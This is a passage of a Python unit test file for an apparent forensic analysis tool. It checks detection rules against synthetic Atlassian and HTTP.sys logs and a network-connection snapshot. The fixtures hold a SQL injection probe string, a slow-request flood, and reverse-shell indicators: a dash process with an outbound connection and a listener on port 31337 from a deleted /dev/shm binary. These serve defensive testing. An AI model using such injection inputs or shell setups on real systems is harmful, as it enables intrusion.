        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "web_access_log")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["atlassian_plugin_upload", "atlassian_setup_reentry"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertTrue(any(t["kind"] == "web.atlassian_exploit" and t["when_utc"].startswith("2026-03-03T09:00:00") for t in rep["timeline"]))
        self.assertNotIn("SeCrEtAtl", repr(rep))

    def test_httperr_log(self):
        head = ("#Software: Microsoft HTTP API 2.0\n#Version: 1.0\n#Date: 2026-03-03 10:00:00\n"
                "#Fields: date time c-ip c-port s-ip s-port cs-version cs-method cs-uri sc-status s-siteid s-reason s-queuename\n")
        log = (head + "2026-03-03 10:00:01 203.0.113.9 50000 10.0.0.1 443 HTTP/1.1 GET /a.aspx?id=1'+AND+1=1--&k=SeCrEtHs 400 1 BadRequest -\n"
               + "".join("2026-03-03 10:00:02 198.51.100.20 50001 10.0.0.1 443 - - - - - Timer_HeaderWait -\n" for _ in range(100))).encode()
        ts, rep = self._go(log)
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "web_access_log")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["httperr_client_rejections", "httperr_slow_request_flood", "web_attack_pattern"])
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))
        self.assertTrue(any(t["kind"] == "web.attack_request" and t["when_utc"].startswith("2026-03-03T10:00:01") for t in rep["timeline"]))
        self.assertNotIn("SeCrEtHs", repr(rep))

    def test_network_connections_snapshot(self):
        import json

        def c(local, lp, remote, rp, state, pid, name, exe):
            return {"proto": "tcp", "local_ip": local, "local_port": lp, "remote_ip": remote, "remote_port": rp, "state": state, "uid": 33,
                    "inode": str(lp), "process": {"pid": pid, "name": name, "exe": exe}}
        snap = {"format": "argus.network_connections/1", "host": "web1", "taken_at": "2026-12-01T10:00:00Z", "connections": [
            c("10.0.0.5", 40000, "198.51.100.4", 443, "ESTABLISHED", 900, "sh", "/usr/bin/dash"),
            c("0.0.0.0", 31337, "0.0.0.0", 0, "LISTEN", 902, "x", "/dev/shm/.x (deleted)"),
            c("0.0.0.0", 443, "0.0.0.0", 0, "LISTEN", 812, "nginx", "/usr/sbin/nginx"),
            c("10.0.0.5", 443, "203.0.113.50", 51000, "ESTABLISHED", 812, "nginx", "/usr/sbin/nginx")]}
        ts, rep = self._go(json.dumps(snap).encode())
        self.assertEqual(ts["e0.classify"]["result"]["result"]["output"]["evidence_type"], "network_connections")
        rules = sorted(f["rule"] for f in rep["findings"] if f["rule"])
        self.assertEqual(rules, ["net_shell_external_connection", "net_suspicious_executable_socket"])
        sh = next(f for f in rep["findings"] if f["rule"] == "net_shell_external_connection")
        self.assertEqual(sh["basis"][0]["locator"], "tcp 10.0.0.5:40000 -> 198.51.100.4:443")
        self.assertTrue(all(f["explanation"]["catalogued"] for f in rep["findings"] if f["rule"]))


if __name__ == "__main__":
    unittest.main()
